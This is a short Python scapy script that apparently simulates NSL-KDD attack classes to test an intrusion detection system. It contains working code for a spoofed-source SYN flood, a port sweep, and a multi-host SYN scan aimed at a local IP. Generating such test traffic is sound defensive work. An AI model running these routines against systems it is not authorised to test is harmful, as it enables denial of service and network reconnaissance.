# replay_attack.py
from scapy.all import *
import time, random

TARGET = "192.168.1.40"  # your own IP — tshark will capture this

def dos_neptune():
    """SYN flood — maps to DoS/neptune in NSL-KDD"""
    print("🔴 Sending DoS (neptune SYN flood)...")
    for i in range(80):
        ip  = IP(src=f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}", dst=TARGET)
        tcp = TCP(sport=RandShort(), dport=80, flags="S")
        send(ip/tcp, verbose=False)
        time.sleep(0.04)
    print("   Done.")

def probe_portsweep():
    """SYN to many ports from one IP — maps to Probe/portsweep"""
    print("🟡 Sending Probe (portsweep)...")
    src = f"10.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
    for port in range(1, 1024):
        ip  = IP(src=src, dst=TARGET)
        tcp = TCP(sport=RandShort(), dport=port, flags="S")
        send(ip/tcp, verbose=False)
        time.sleep(0.003)
    print("   Done.")

def probe_satan():
    """SYN sweep across multiple ports and hosts — maps to Probe/satan"""
    print("🟡 Sending Probe (satan)...")
    for i in range(60):
        dst = f"192.168.1.{random.randint(1,50)}"
        ip  = IP(src="10.0.0.1", dst=dst)
        tcp = TCP(sport=RandShort(), dport=random.choice([21,22,23,25,80,443,8080]), flags="S")
        send(ip/tcp, verbose=False)
        time.sleep(0.05)
    print("   Done.")

if __name__ == "__main__":
    print(f"Target: {TARGET}")
    print("Starting attack simulation — watch your IDS terminal\n")
    dos_neptune()
    time.sleep(6)   # wait for flow window to reset
    probe_portsweep()
    time.sleep(6)
    probe_satan()
    print("\n✅ All simulations done.")